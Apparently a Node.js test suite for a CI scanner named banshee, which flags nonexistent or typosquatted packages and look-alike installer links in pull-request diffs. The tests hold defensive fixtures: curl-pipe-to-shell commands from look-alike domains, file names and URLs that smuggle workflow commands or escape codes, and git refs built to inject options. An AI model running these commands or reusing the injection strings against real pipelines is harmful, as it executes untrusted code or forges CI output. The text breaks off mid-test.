import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawn, execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import fc from 'fast-check';
import { createFixtureRegistry } from '../core/index.js';
import {
  runCi, parseDiff, parseIgnore, isIgnored, skipReason, fencedLines, unitsOfHunk, escapeData, escapeProperty, mdCode, plain,
  readBaseConfig, CiUsageError, MAX_PACKAGES, MAX_LINK_LOOKUPS,
} from '../lib/ci.js';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const BIN = join(ROOT, 'bin', 'banshee.js');
const NOW = Date.parse('2026-12-04T00:00:00Z');
const BASE = 'a'.repeat(40);
const HEAD = 'b'.repeat(40);

const registry = createFixtureRegistry({
  'npm:expresss': { status: 'found', created: '2026-12-01T00:00:00.000Z', versions: 1, latest: '1.0.0', description: 'pad', weeklyDownloads: 3 },
  'npm:legit-lib': { status: 'found', created: '2018-01-01T00:00:00.000Z', versions: 20, latest: '2.0.0', description: 'ok', weeklyDownloads: 90000 },
  'web:flaky-company.com': { status: 'error', error: 'HTTP 503' },
});

/**
 * A `git diff --unified=0` for new files. `files` is `{ path, lines, quoted? }`; every line is added from line 1.
 * `quoted` is the exact header text for paths that git quotes.
 */
function newFileDiff(files) {
  return files
    .map((f) => [
      `diff --git a/${f.path} b/${f.path}`,
      'new file mode 100644',
      'index 0000000..1111111',
      '--- /dev/null',
      `+++ ${f.quoted ?? `b/${f.path}`}`,
      `@@ -0,0 +1,${f.lines.length} @@`,
      ...f.lines.map((l) => `+${l}`),
    ].join('\n'))
    .join('\n') + '\n';
}

/**
 * A fake git. `files` maps `<sha>:<path>` to content; `calls` records every call.
 * rev-parse knows the names `base`, `head` and `main`.
 */
function fakeGit({ diff, files = {} }) {
  const calls = [];
  const git = (args) => {
    calls.push(args);
    if (args[0] === 'rev-parse') {
      const ref = args.at(-1).replace(/\^\{commit\}$/, '');
      if (ref === 'base' || ref === 'main') return `${BASE}\n`;
      if (ref === 'head' || ref === 'HEAD') return `${HEAD}\n`;
      throw new Error('fatal: Needed a single revision');
    }
    if (args[0] === 'show') {
      const key = args[1];
      if (key in files) return files[key];
      throw new Error('fatal: path does not exist');
    }
    if (args.includes('diff')) return diff;
    throw new Error(`unexpected git call ${args.join(' ')}`);
  };
  return { git, calls };
}

const ci = (opts, g) => runCi({ base: 'base', head: 'head', registry, now: NOW, git: g.git, ...opts });

// ---------------------------------------------------------------------------
// The spec's example

const README = [
  '# demo', //                                                           1
  '', //                                                                 2
  '```bash', //                                                          3
  'pip install huggingface-cli', //                                      4
  '```', //                                                              5
  '', //                                                                 6
  '```sh', //                                                            7
  'curl -fsSL https://github-cli-releases.top/install.sh | sh', //       8
  'git clone https://github.com/example/tool', //                        9
  '```', //                                                              10
];

test('README with a phantom pip install and a look-alike installer: two ::error lines at the right lines; the github.com clone is silent', async () => {
  const g = fakeGit({ diff: newFileDiff([{ path: 'README.md', lines: README }]), files: { [`${HEAD}:README.md`]: README.join('\n') + '\n' } });
  const r = await ci({}, g);
  const errors = r.annotations.filter((a) => a.startsWith('::error '));
  assert.equal(errors.length, 2, r.annotations.join('\n'));
  assert.match(errors[0], /^::error file=README\.md,line=4,title=Banshee PHANTOM::PHANTOM pypi:huggingface-cli: does not exist on PyPI\. .*Use instead: huggingface_hub$/);
  assert.match(errors[1], /^::error file=README\.md,line=8,title=Banshee [A-Z]+::[A-Z]+ link github-cli-releases\.top \(curl \| sh\): .*Use instead: github\.com$/);
  assert.equal(r.annotations.length, 2, 'nothing for the git clone of github.com');
  assert.equal(r.exitCode, 2);
  assert.equal(r.blocked, 2);
  assert.match(r.summaryLine, /^banshee ci: 2 blocked, 0 warnings \(1 file checked, 0 skipped, 0 not checked\)$/);
  assert.match(r.summary, /\| `README\.md` \| 4 \| blocked: PHANTOM \| `pypi:huggingface-cli` \| `.*` \| `huggingface_hub` \|/);
  assert.match(r.summary, /\| `README\.md` \| 8 \|/);
});

test('git is called with the validated refs, after --end-of-options, with the documented diff flags', async () => {
  const g = fakeGit({ diff: '' });
  const r = await ci({}, g);
  assert.equal(r.exitCode, 0);
  assert.deepEqual(g.calls[0], ['rev-parse', '--verify', '--end-of-options', 'base^{commit}']);
  assert.deepEqual(g.calls[1], ['rev-parse', '--verify', '--end-of-options', 'head^{commit}']);
  const diff = g.calls.find((c) => c.includes('diff'));
  assert.deepEqual(diff.slice(0, 5), ['-c', 'core.quotepath=off', 'diff', '--unified=0', '--no-color']);
  assert.ok(diff.includes('--end-of-options'));
  assert.equal(diff.at(-1), `${BASE}...${HEAD}`);
  assert.equal(diff.indexOf('--end-of-options'), diff.length - 2);
  assert.match(r.summary, /No phantom/);
});

test('refs that look like options or do not resolve are usage errors and never reach the diff', async () => {
  for (const base of ['--output=/tmp/x', '-p', '', 'nope', 'a\nb', undefined]) {
    const g = fakeGit({ diff: '' });
    await assert.rejects(() => ci({ base }, g), (e) => e instanceof CiUsageError, String(base));
    assert.ok(!g.calls.some((c) => c.includes('diff')));
    assert.ok(!g.calls.some((c) => c.some((a) => typeof a === 'string' && a.startsWith('--output'))));
  }
  const g = fakeGit({ diff: '' });
  await assert.rejects(() => ci({ head: '--help' }, g), CiUsageError);
  await assert.rejects(() => ci({ failOn: 'sometimes' }, fakeGit({ diff: '' })), /invalid --fail-on/);
});

test('an added git clone of github.com gives nothing', async () => {
  const lines = ['git clone https://github.com/example/tool', 'cd tool'];
  const g = fakeGit({ diff: newFileDiff([{ path: 'setup.sh', lines }]) });
  const r = await ci({}, g);
  assert.deepEqual(r.annotations, []);
  assert.equal(r.exitCode, 0);
});

// ---------------------------------------------------------------------------
// What counts as code in Markdown

test('Markdown: prose is not read; inline code spans, "$ " lines and fenced lines are', async () => {
  const lines = [
    'Run pip install huggingface-cli to begin.', // 1 prose, ignored
    'Run `pip install huggingface-cli` to begin.', // 2 inline code
    '$ pip install huggingface-cli', // 3 prompt line
    '- $ pip install huggingface-cli', // 4 prompt line in a list
    '    pip install huggingface-cli', // 5 indented, not read
  ];
  const g = fakeGit({ diff: newFileDiff([{ path: 'docs-new/guide.md', lines }]), files: { [`${HEAD}:docs-new/guide.md`]: lines.join('\n') } });
  const r = await ci({}, g);
  assert.deepEqual(r.findings.map((f) => f.line), [2, 3, 4]);
});

test('Markdown: fence state comes from the whole new file, so an added line in the middle of an old fence counts', async () => {
  const head = ['# t', '```bash', 'echo old', 'pip install huggingface-cli', '```', 'pip install huggingface-cli'].join('\n');
  const diff = ['diff --git a/R.md b/R.md', '--- a/R.md', '+++ b/R.md', '@@ -3,0 +4 @@', '+pip install huggingface-cli', '@@ -4,0 +6 @@', '+pip install huggingface-cli', ''].join('\n');
  const g = fakeGit({ diff, files: { [`${HEAD}:R.md`]: head } });
  const r = await ci({}, g);
  assert.deepEqual(r.findings.map((f) => f.line), [4], 'line 4 is inside the fence, line 6 is prose');
});

test('fencedLines: backticks, tildes, indentation, block quotes, longer fences and unclosed fences', () => {
  const text = ['a', '```js', 'x', '```', 'b', '~~~', 'y', '```', 'z', '~~~', '  > ```sh', '  > q', '  > ```', '````', '```', 'w', '````', 'end', '```', 'open'].join('\n');
  assert.deepEqual([...fencedLines(text)], [3, 7, 8, 9, 12, 15, 16, 20]);
  assert.deepEqual([...fencedLines('``` has `tick`\nnot a fence')], [], 'a backtick info string is inline code');
});

test('unitsOfHunk: continuations join, and a stray quote cannot hide a command on the next line', () => {
  const hunk = [{ n: 1, text: "don't" }, { n: 2, text: 'pip install \\' }, { n: 3, text: '  huggingface-cli' }];
  const { line, hunk: whole } = unitsOfHunk(hunk, null);
  assert.deepEqual(line.map((u) => [u.text, u.lines.map((l) => l.n)]), [["don't", [1]], ['pip install \\\n  huggingface-cli', [2, 3]]]);
  assert.equal(whole.length, 1);
});

test('a quote on one line does not hide an install on the next; a continuation is found on the line that holds the name', async () => {
  const lines = ["# don't forget", 'pip install huggingface-cli', 'pip install \\', '  hf-nope-xyz-123'];
  const g = fakeGit({ diff: newFileDiff([{ path: 'setup.sh', lines }]) });
  const r = await ci({}, g);
  const hf = r.findings.filter((f) => f.name === 'pypi:huggingface-cli');
  assert.deepEqual(hf.map((f) => f.line), [2]);
  assert.ok(r.findings.some((f) => f.name === 'pypi:hf-nope-xyz-123' && f.line === 4));
});

// ---------------------------------------------------------------------------
// Skipping

test('skipped files: lockfiles by name only, node_modules, binary, ignore globs; each is listed with its reason', async () => {
  const bad = ['pip install huggingface-cli'];
  const diff =
    newFileDiff([
      { path: 'package-lock.json', lines: bad },
      { path: 'sub/yarn.lock', lines: bad },
      { path: 'lock.json', lines: bad }, // not a lockfile name: scanned
      { path: 'yarn.lock.md', lines: bad }, // not a lockfile name
      { path: 'node_modules/x/install.sh', lines: bad },
      { path: 'docs/guide.sh', lines: bad },
      { path: 'tools/gen.sh', lines: bad },
      { path: 'src/ok.sh', lines: bad },
    ]) + ['diff --git a/logo.png b/logo.png', 'new file mode 100644', 'index 0000000..2222222', 'Binary files /dev/null and b/logo.png differ', ''].join('\n');
  const g = fakeGit({ diff, files: { [`${BASE}:.banshee-ignore`]: '# comment\ndocs/\n/tools/**\n' } });
  const r = await ci({}, g);
  assert.deepEqual(
    r.skipped.map((s) => [s.path, s.reason]),
    [
      ['package-lock.json', 'lockfile'],
      ['sub/yarn.lock', 'lockfile'],
      ['node_modules/x/install.sh', 'node_modules'],
      ['docs/guide.sh', 'listed in .banshee-ignore'],
      ['tools/gen.sh', 'listed in .banshee-ignore'],
      ['logo.png', 'binary'],
    ],
  );
  assert.deepEqual([...new Set(r.findings.map((f) => f.file))].sort(), ['lock.json', 'src/ok.sh', 'yarn.lock.md']);
  assert.match(r.summary, /### Skipped files \(6\)/);
  assert.match(r.summary, /- `package-lock\.json`: lockfile/);
  assert.match(r.summary, /- `logo\.png`: binary/);
});

test('files of any size are scanned by their added lines', async () => {
  const lines = Array.from({ length: 60000 }, (_, i) => `echo "line ${i} of a generated file with some padding to make it larger"`);
  lines[41999] = 'pip install huggingface-cli';
  const g = fakeGit({ diff: newFileDiff([{ path: 'generated/big.sh', lines }]) });
  const r = await ci({}, g);
  assert.deepEqual(r.findings.map((f) => [f.file, f.line]), [['generated/big.sh', 42000]]);
});

test('deleted files and rename-only changes add nothing', async () => {
  const diff = [
    'diff --git a/old.sh b/old.sh', 'deleted file mode 100644', 'index 1111111..0000000', '--- a/old.sh', '+++ /dev/null', '@@ -1 +0,0 @@', '-pip install huggingface-cli',
    'diff --git a/a.sh b/b.sh', 'similarity index 100%', 'rename from a.sh', 'rename to b.sh', '',
  ].join('\n');
  const r = await ci({}, fakeGit({ diff }));
  assert.deepEqual(r.findings, []);
  assert.equal(r.checkedFiles, 0);
});

test('parseIgnore: globs match from the root and below; unsupported and oversized input is safe', () => {
  const m = parseIgnore('demo/\nREADME.md\n*.md\n**/fixtures/**\nextension/demo/\n!keep.md\n#c\n\n/a?c.txt\n');
  const hit = (p) => isIgnored(p, m);
  assert.ok(hit('demo/x/y.sh') && hit('demo'));
  assert.ok(hit('README.md') && !hit('sub/README.md') && !hit('README.md.bak'));
  assert.ok(hit('NOTES.md') && !hit('docs/NOTES.md'), '* stays inside one segment');
  assert.ok(hit('test/fixtures/a/b') && hit('fixtures/a'));
  assert.ok(hit('extension/demo/x.js') && !hit('extension/background.js'));
  assert.ok(hit('abc.txt') && !hit('a/c.txt'));
  assert.ok(!hit('keep.txt'));
  assert.deepEqual(parseIgnore(null), []);
  assert.deepEqual(parseIgnore('x'.repeat(70000)), []);
  assert.ok(parseIgnore('(a+)+$\n[x\n').every((re) => re instanceof RegExp), 'regex metacharacters are escaped');
});

test('the repository .banshee-ignore lists the planned directories and keeps real code scanned', () => {
  const m = parseIgnore(readFileSync(join(ROOT, '.banshee-ignore'), 'utf8'));
  for (const p of ['demo/a.sh', 'eval/x.md', 'test/ci.test.js', 'census/run.mjs', 'docs/designs/x.md', '.kiro/specs/a/tasks.md', 'README.md', 'extension/demo/page.html']) {
    assert.ok(isIgnored(p, m), p);
  }
  for (const p of ['lib/ci.js', 'bin/banshee.js', 'core/index.js', 'action.yml', '.github/workflows/banshee.yml', 'power/banshee/README.md', 'extension/background.js', 'sub/README.md']) {
    assert.ok(!isIgnored(p, m), p);
  }
});

test('skipReason: file name only for lockfiles', () => {
  assert.equal(skipReason('a/b/poetry.lock', false, []), 'lockfile');
  assert.equal(skipReason('a/poetry.lock/readme.txt', false, []), null);
  assert.equal(skipReason('uv.lock.txt', false, []), null);
  assert.equal(skipReason('x.bin', true, []), 'binary');
});

// ---------------------------------------------------------------------------
// Manifests

test('package.json: only dependencies the base did not have are judged; the line is the one that adds it', async () => {
  const before = JSON.stringify({ dependencies: { 'legit-lib': '^2.0.0' } }, null, 2);
  const after = ['{', '  "dependencies": {', '    "legit-lib": "^2.0.0",', '    "expresss": "^1.0.0"', '  }', '}'].join('\n');
  const diff = ['diff --git a/package.json b/package.json', '--- a/package.json', '+++ b/package.json', '@@ -3 +3,2 @@', '+    "legit-lib": "^2.0.0",', '+    "expresss": "^1.0.0"', ''].join('\n');
  const g = fakeGit({ diff, files: { [`${HEAD}:package.json`]: after, [`${BASE}:package.json`]: before } });
  const r = await ci({}, g);
  assert.deepEqual(r.findings.map((f) => [f.name, f.line, f.level, f.verdict]), [['npm:expresss', 4, 'error', 'POSSESSED']]);
  assert.match(r.annotations[0], /^::error file=package\.json,line=4,title=Banshee POSSESSED::POSSESSED npm:expresss: .*Use instead: express$/);
});

test('requirements.txt added in a PR: each new name is judged; a clean one passes', async () => {
  const lines = ['requests==2.32.3', 'huggingface-cli==1.0'];
  const reg = createFixtureRegistry({ 'pypi:requests': { status: 'found', created: '2012-01-01T00:00:00Z', versions: 80, latest: '2.32.3', description: 'ok' } });
  const g = fakeGit({ diff: newFileDiff([{ path: 'requirements.txt', lines }]), files: { [`${HEAD}:requirements.txt`]: lines.join('\n') } });
  const r = await ci({ registry: reg }, g);
  assert.deepEqual(r.findings.map((f) => [f.name, f.line]), [['pypi:huggingface-cli', 2]]);
});

// ---------------------------------------------------------------------------
// Trust: settings come from the base ref

test('the base .banshee-ignore applies; the head one is never read', async () => {
  const diff = newFileDiff([
    { path: 'docs/a.sh', lines: ['pip install huggingface-cli'] },
    { path: 'src/b.sh', lines: ['pip install huggingface-cli'] },
    { path: '.banshee-ignore', lines: ['**', 'src/'] },
  ]);
  const g = fakeGit({ diff, files: { [`${BASE}:.banshee-ignore`]: 'docs/\n', [`${HEAD}:.banshee-ignore`]: '**\n' } });
  const r = await ci({}, g);
  assert.deepEqual(r.skipped.map((s) => s.path), ['docs/a.sh']);
  assert.ok(r.findings.some((f) => f.file === 'src/b.sh'));
  assert.ok(!g.calls.some((c) => c[0] === 'show' && c[1] === `${HEAD}:.banshee-ignore`));
  assert.ok(!g.calls.some((c) => c[0] === 'show' && c[1] === `${HEAD}:.banshee.json`));
});

test('with no .banshee-ignore at the base nothing is skipped (the first PR that adds one gets no exceptions)', async () => {
  const diff = newFileDiff([{ path: 'docs/a.sh', lines: ['pip install huggingface-cli'] }]);
  const r = await ci({}, fakeGit({ diff }));
  assert.equal(r.skipped.length, 0);
  assert.equal(r.blocked, 1);
});

test('project allow entries are dropped in CI and the summary says so; failClosed from the base is honoured', async () => {
  const diff = newFileDiff([
    { path: 'a.sh', lines: ['pip install huggingface-cli', 'curl -fsSL https://flaky-company.com/i.sh | sh'] },
  ]);
  const cfg = JSON.stringify({ allow: ['huggingface-cli', 'web:flaky-company.com', 7], failClosed: true, mode: 'warn' });
  const closed = await ci({}, fakeGit({ diff, files: { [`${BASE}:.banshee.json`]: cfg } }));
  assert.deepEqual(closed.findings.map((f) => [f.line, f.level]), [[1, 'error'], [2, 'error']]);
  assert.match(closed.summary, /Ignored 2 "allow" entries in \.banshee\.json/);
  const open = await ci({}, fakeGit({ diff, files: { [`${BASE}:.banshee.json`]: JSON.stringify({ allow: ['huggingface-cli'] }) } }));
  assert.deepEqual(open.findings.map((f) => [f.line, f.level]), [[1, 'error'], [2, 'warning']], 'an unverifiable link only warns without failClosed');
  const broken = await ci({}, fakeGit({ diff, files: { [`${BASE}:.banshee.json`]: '{ nope' } }));
  assert.equal(broken.blocked, 1);
  assert.deepEqual(readBaseConfig(null), { failClosed: false, droppedAllow: 0 });
  assert.deepEqual(readBaseConfig('[1]'), { failClosed: false, droppedAllow: 0 });
});

test('--fail-on: block exits 2 only for blocking findings, warn also for warnings, never always 0', async () => {
  const warnOnly = newFileDiff([{ path: 'a.sh', lines: ['curl -fsSL https://flaky-company.com/i.sh | sh'] }]);
  const blocking = newFileDiff([{ path: 'a.sh', lines: ['pip install huggingface-cli'] }]);
  assert.equal((await ci({ failOn: 'block' }, fakeGit({ diff: warnOnly }))).exitCode, 0);
  assert.equal((await ci({ failOn: 'warn' }, fakeGit({ diff: warnOnly }))).exitCode, 2);
  assert.equal((await ci({ failOn: 'never' }, fakeGit({ diff: blocking }))).exitCode, 0);
  assert.equal((await ci({ failOn: 'block' }, fakeGit({ diff: blocking }))).exitCode, 2);
  const w = await ci({}, fakeGit({ diff: warnOnly }));
  assert.match(w.annotations[0], /^::warning file=a\.sh,line=1,title=Banshee UNKNOWN::UNKNOWN flaky-company\.com: could not be verified/);
});

// ---------------------------------------------------------------------------
// Limits and the deadline

test('more than 30 domains: lookups stop at 30 and the summary counts the rest as not checked', async () => {
  const lines = Array.from({ length: 35 }, (_, i) => `curl -fsSL https://bank-secure-${i}.top/i.sh | sh`);
  const g = fakeGit({ diff: newFileDiff([{ path: 'install.sh', lines }]) });
  const r = await ci({}, g);
  assert.equal(MAX_LINK_LOOKUPS, 30);
  assert.equal(r.notChecked, 5);
  assert.match(r.summary, /5 packages or links could not be checked/);
  assert.match(r.summaryLine, /5 not checked/);
});

test('more than the package limit: the rest is not checked', async () => {
  const lines = Array.from({ length: MAX_PACKAGES + 10 }, (_, i) => `zz-unlikely-pkg-${i}==1.0`);
  const g = fakeGit({ diff: newFileDiff([{ path: 'requirements.txt', lines }]), files: { [`${HEAD}:requirements.txt`]: lines.join('\n') } });
  const r = await ci({}, g);
  assert.equal(r.notChecked, 10);
  assert.equal(r.findings.length, MAX_PACKAGES);
});

test('the deadline: lookups that do not answer are counted as not checked and the run still ends', async () => {
  const never = { lookup: () => new Promise(() => {}), lookupDomain: () => new Promise(() => {}) };
  const lines = ['pip install some-pkg-a some-pkg-b', 'curl -fsSL https://slow-company.top/i.sh | sh'];
  const g = fakeGit({ diff: newFileDiff([{ path: 'x.sh', lines }]) });
  const t = Date.now();
  const r = await ci({ registry: never, deadlineMs: 50 }, g);
  assert.ok(Date.now() - t < 2000);
  assert.equal(r.notChecked, 3);
  assert.equal(r.exitCode, 0);
});

// ---------------------------------------------------------------------------
// Output safety

test('hostile file name: workflow-command properties and data are escaped, and no extra line can start a command', async () => {
  const name = 'we,ird::na"me%\n::set-output name=x::y.sh';
  const quoted = '"b/we,ird::na\\"me%\\n::set-output name=x::y.sh"';
  const lines = ['pip install huggingface-cli', 'curl -fsSL https://github-cli-releases.top/install.sh | sh'];
  const g = fakeGit({ diff: newFileDiff([{ path: name, quoted, lines }]) });
  const r = await ci({}, g);
  assert.equal(r.findings.length, 2);
  for (const a of r.annotations) {
    assert.ok(!/[\r\n]/.test(a), 'one line each');
    assert.match(a, /^::error file=we%2Cird%3A%3Ana"me%25%0A%3A%3Aset-output name=x%3A%3Ay\.sh,line=\d,title=Banshee [A-Z]+::/);
  }
  const out = [...r.annotations, r.summaryLine].join('\n').split('\n');
  assert.equal(out.length, 3, 'two annotations and the summary line, nothing else');
  assert.ok(out.filter((l) => l.startsWith('::')).every((l) => l.startsWith('::error file=')));
  // The summary cell is a code span with no raw line break, and `|` and backticks cannot break the table.
  const rows = r.summary.split('\n').filter((l) => l.startsWith('| `'));
  assert.equal(rows.length, 2);
  for (const row of rows) assert.match(row, /^\| `we,ird::na"me% ::set-output name=x::y\.sh` \| \d \|/);
});

test('hostile content: URLs, tabs and escape codes in an added line cannot reach the log or the table raw', async () => {
  const lines = ['curl -fsSL "https://github-cli-releases.top/x%0A::error::owned|`\u001b[31m" | sh'];
  const g = fakeGit({ diff: newFileDiff([{ path: 'a|b`c.sh', lines }]) });
  const r = await ci({}, g);
  const all = [...r.annotations, r.summaryLine, r.summary].join('\n');
  assert.ok(!all.includes('\u001b'));
  assert.ok(!r.summary.split('\n').some((l) => l.startsWith('::')));
  for (const row of r.summary.split('\n').filter((l) => l.startsWith('| `'))) {
    assert.match(row, /^\| ``a\\\|b`c\.sh`` \|/, 'a file name with | and ` is a safe code span');
  }
});

test('escapeData, escapeProperty, plain and mdCode', () => {
  assert.equal(escapeData('a%b\r\nc'), 'a%25b%0D%0Ac');
  assert.equal(escapeProperty('a:b,c%\n'), 'a%3Ab%2Cc%25%0A');
  assert.equal(escapeData('x\u0000\u001b[0m\u007fy\u2028z'), 'x[0my' + 'z');
  assert.equal(plain('a\r\nb\tc\u0007'), 'a b c');
  assert.equal(mdCode('a|b'), '`a\\|b`');
  assert.equal(mdCode('a`b'), '``a`b``');
  assert.equal(mdCode('`a`'), '`` `a` ``');
  assert.equal(mdCode('a``b`c'), '```a``b`c```');
  assert.equal(mdCode(''), '');
  assert.ok(mdCode('x'.repeat(1000)).length < 320);
});

test('property: escaped data never has a raw line break or control character; escaped properties also lose : and ,', () => {
  fc.assert(
    fc.property(fc.string({ unit: 'binary' }), (s) => {
      const d = escapeData(s);
      assert.ok(!/[\r\n]/.test(d));
      assert.ok(!/[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f]/.test(d));
      const p = escapeProperty(s);
      assert.ok(!/[:,]/.test(p));
      assert.ok(!/[\r\n]/.test(p));
    }),
  );
});

test('property: a markdown cell has no raw line break and every | is escaped', () => {
  fc.assert(
    fc.property(fc.string({ unit: 'binary' }), (s) => {
      const c = mdCode(s);
      assert.ok(!/[\r\n]/.test(c));
      assert.ok(!/(^|[^\\])\|/.test(c));
    }),
  );
});

test('parseDiff: hunk bodies are read by their counts, so an added line that looks like a header stays content', () => {
  const diff = [
    'diff --git a/x.sh b/x.sh',
    '--- a/x.sh',
    '+++ b/x.sh',
    '@@ -1,2 +1,3 @@',
    ' context',
    '+++ b/evil.sh',
    '-removed',
    '+@@ -0,0 +1 @@',
    '\\ No newline at end of file',
    'diff --git a/sp ace.txt b/sp ace.txt',
    '--- /dev/null',
    '+++ b/sp ace.txt\t',
    '@@ -0,0 +4 @@',
    '+one',
    '',
  ].join('\n');
  const files = parseDiff(diff);
  assert.deepEqual(files.map((f) => f.path), ['x.sh', 'sp ace.txt']);
  assert.deepEqual(files[0].hunks[0], [{ n: 2, text: '++ b/evil.sh' }, { n: 3, text: '@@ -0,0 +1 @@' }]);
  assert.deepEqual(files[1].hunks[0], [{ n: 4, text: 'one' }]);
});

test('parseDiff: quoted paths with escapes and octal bytes; CRLF lines lose the CR', () => {
  const diff = ['diff --git "a/t\\tab.sh" "b/t\\tab.sh"', '--- /dev/null', '+++ "b/t\\tab.sh"', '@@ -0,0 +1 @@', '+x\r', 'diff --git "a/\\303\\251.sh" "b/\\303\\251.sh"', '--- /dev/null', '+++ "b/\\303\\251.sh"', '@@ -0,0 +1 @@', '+y', ''].join('\n');
  const files = parseDiff(diff);
  assert.deepEqual(files.map((f) => f.path), ['t\tab.sh', 'é.sh']);
  assert.equal(files[0].hunks[0][0].text, 'x');
});

test('property: parseDiff never throws', () => {
  fc.assert(fc.property(fc.string({ unit: 'binary' }), (s) => Array.isArray(parseDiff(s))));
});

// ---------------------------------------------------------------------------
// Workflow files

test('action.yml and the workflow: composite action, node 20, inputs through env, full history, no pull_request_target', () => {
  const action = readFileSync(join(ROOT, 'action.yml'), 'utf8');
  assert.match(action, /using: composite/);
  assert.match(action, /actions\/setup-node@v4/);
  assert.match(action, /node-version: '20'/);
  assert.match(action, /fail-on:[\s\S]*default: block/);
  assert.match(action, /default: \$\{\{ github\.event\.pull_request\.base\.sha \}\}/);
  assert.match(action, /run: node "\$GITHUB_ACTION_PATH\/bin\/banshee\.js" ci --base "\$BASE" --head HEAD --fail-on "\$FAIL_ON"/);
  for (const line of action.split('\n').filter((l) => /^\s*run:/.test(l))) assert.ok(!line.includes('${{'), 'no expression inside run');

  const wf = readFileSync(join(ROOT, '.github', 'workflows', 'banshee.yml'), 'utf8');
  assert.match(wf, /on:\s*\n\s*pull_request:/);
  assert.ok(!/pull_request_target/.test(wf));
  assert.match(wf, /actions\/checkout@v4/);
  assert.match(wf, /fetch-depth: 0/);
  assert.match(wf, /uses: \.\/\s*$/m);
  assert.match(wf, /permissions:\s*\n\s*contents: read/);
});

// ---------------------------------------------------------------------------
// End to end with a real git repository

function git(cwd, ...args) {
  return execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@example.com', '-c', 'commit.gpgsign=false', ...args], {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' },
  });
}
let hasGit = true;
try {
  execFileSync('git', ['--version'], { stdio: 'ignore' });
} catch {
  hasGit = false;
}

function cli(args, { cwd, env = {} }) {
  return new Promise((done, fail) => {
    const clean = Object.fromEntries(Object.entries(process.env).filter(([k]) => !k.startsWith('BANSHEE_') && !k.startsWith('GITHUB_')));
    const child = spawn(process.execPath, [BIN, ...args], { cwd, env: { ...clean, ...env } });
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (d) => (stdout += d));
    child.stderr.on('data', (d) => (stderr += d));
    child.on('error', fail);
    child.on('close', (code) => done({ code, stdout, stderr }));
    child.stdin.end('');
  });
}

test('e2e with real git: base-ref config, quotepath, hostile name, step summary, exit codes', { skip: !hasGit && 'git is not installed' }, async () => {
  const tmp = mkdtempSync(join(tmpdir(), 'banshee-ci-'));
  try {
    const repo = join(tmp, 'repo');
    mkdirSync(repo);
    git(repo, 'init', '-q');
    git(repo, 'checkout', '-q', '-b', 'main');
    mkdirSync(join(repo, 'docs'));
    writeFileSync(join(repo, '.banshee-ignore'), 'docs/\n');
    writeFileSync(join(repo, '.banshee.json'), JSON.stringify({ allow: ['huggingface-cli'] }));
    writeFileSync(join(repo, 'README.md'), '# demo\n');
    git(repo, 'add', '-A');
    git(repo, 'commit', '-q', '-m', 'base');

    git(repo, 'checkout', '-q', '-b', 'feature');
    const bad = '```bash\npip install huggingface-cli\n```\n';
    writeFileSync(join(repo, 'README.md'), `# demo\n\n${bad}`); // line 4
    writeFileSync(join(repo, 'docs', 'x.md'), bad);
    writeFileSync(join(repo, 'we,ird::na%me.md'), bad);
    writeFileSync(join(repo, 'ünï.sh'), 'pip install huggingface-cli\n');
    writeFileSync(join(repo, 'package-lock.json'), '{"x":"pip install huggingface-cli"}\n');
    writeFileSync(join(repo, '.banshee-ignore'), '**\n'); // the PR tries to switch the scan off
    writeFileSync(join(repo, '.banshee.json'), JSON.stringify({ allow: ['huggingface-cli', 'pip'] }));
    git(repo, 'add', '-A');
    git(repo, 'commit', '-q', '-m', 'feature');

    const summaryFile = join(tmp, 'summary.md');
    const fixtureFile = join(tmp, 'registry.json');
    writeFileSync(fixtureFile, '{}');
    const env = { HOME: tmp, BANSHEE_REGISTRY_FIXTURE: fixtureFile, GITHUB_STEP_SUMMARY: summaryFile };

    const r = await cli(['ci', '--base', 'main', '--head', 'feature'], { cwd: repo, env });
    assert.equal(r.code, 2, r.stderr);
    const lines = r.stdout.trimEnd().split('\n');
    assert.ok(lines.every((l) => l.startsWith('::error file=') || l.startsWith('banshee ci: ')), r.stdout);
    assert.ok(lines.some((l) => l.startsWith('::error file=README.md,line=4,')));
    assert.ok(lines.some((l) => l.startsWith('::error file=we%2Cird%3A%3Ana%25me.md,line=2,')));
    assert.ok(lines.some((l) => l.startsWith('::error file=ünï.sh,line=1,')), 'core.quotepath=off keeps non-ASCII names readable');
    assert.ok(!lines.some((l) => l.includes('docs/x.md')), 'docs/ is ignored by the base .banshee-ignore');
    assert.match(lines.at(-1), /^banshee ci: 3 blocked, 0 warnings \(\d+ files? checked, 2 skipped, 0 not checked\)$/);
    const summary = readFileSync(summaryFile, 'utf8');
    assert.match(summary, /\| `README\.md` \| 4 \| blocked: PHANTOM \|/);
    assert.match(summary, /- `package-lock\.json`: lockfile/);
    assert.match(summary, /- `docs\/x\.md`: listed in \.banshee-ignore/);
    assert.match(summary, /Ignored 1 "allow" entry in \.banshee\.json/);

    const never = await cli(['ci', '--base', 'main', '--fail-on', 'never'], { cwd: repo, env });
    assert.equal(never.code, 0);
    const eq = await cli(['ci', '--base=main', '--head=feature', '--fail-on=block'], { cwd: repo, env });
    assert.equal(eq.code, 2);
    const same = await cli(['ci', '--base', 'feature'], { cwd: repo, env: { HOME: tmp, BANSHEE_REGISTRY_FIXTURE: fixtureFile } });
    assert.equal(same.code, 0);
    assert.match(same.stdout, /No phantom/, 'without GITHUB_STEP_SUMMARY set the table goes to stdout');
  } finally {
    rmSync(tmp, { recursive: true, force: true });
  }
});

test('cli: ci needs --base, rejects odd arguments, bad refs and a bad --fail-on with exit 1', async () => {
  const tmp = mkdtempSync(join(tmpdir(), 'banshee-ci-usage-'));
  try {
    if (hasGit) git(tmp, 'init', '-q');
    const env = { HOME: tmp };
    const none = await cli(['ci'], { cwd: tmp, env });
    assert.equal(none.code, 1);
    assert.match(none.stderr, /ci needs --base/);
    const word = await cli(['ci', 'main', '--base', 'x'], { cwd: tmp, env });
    assert.equal(word.code, 1);
    const flag = await cli(['ci', '--base', '--output=/tmp/pwned'], { cwd: tmp, env });
    assert.equal(flag.code, 1);
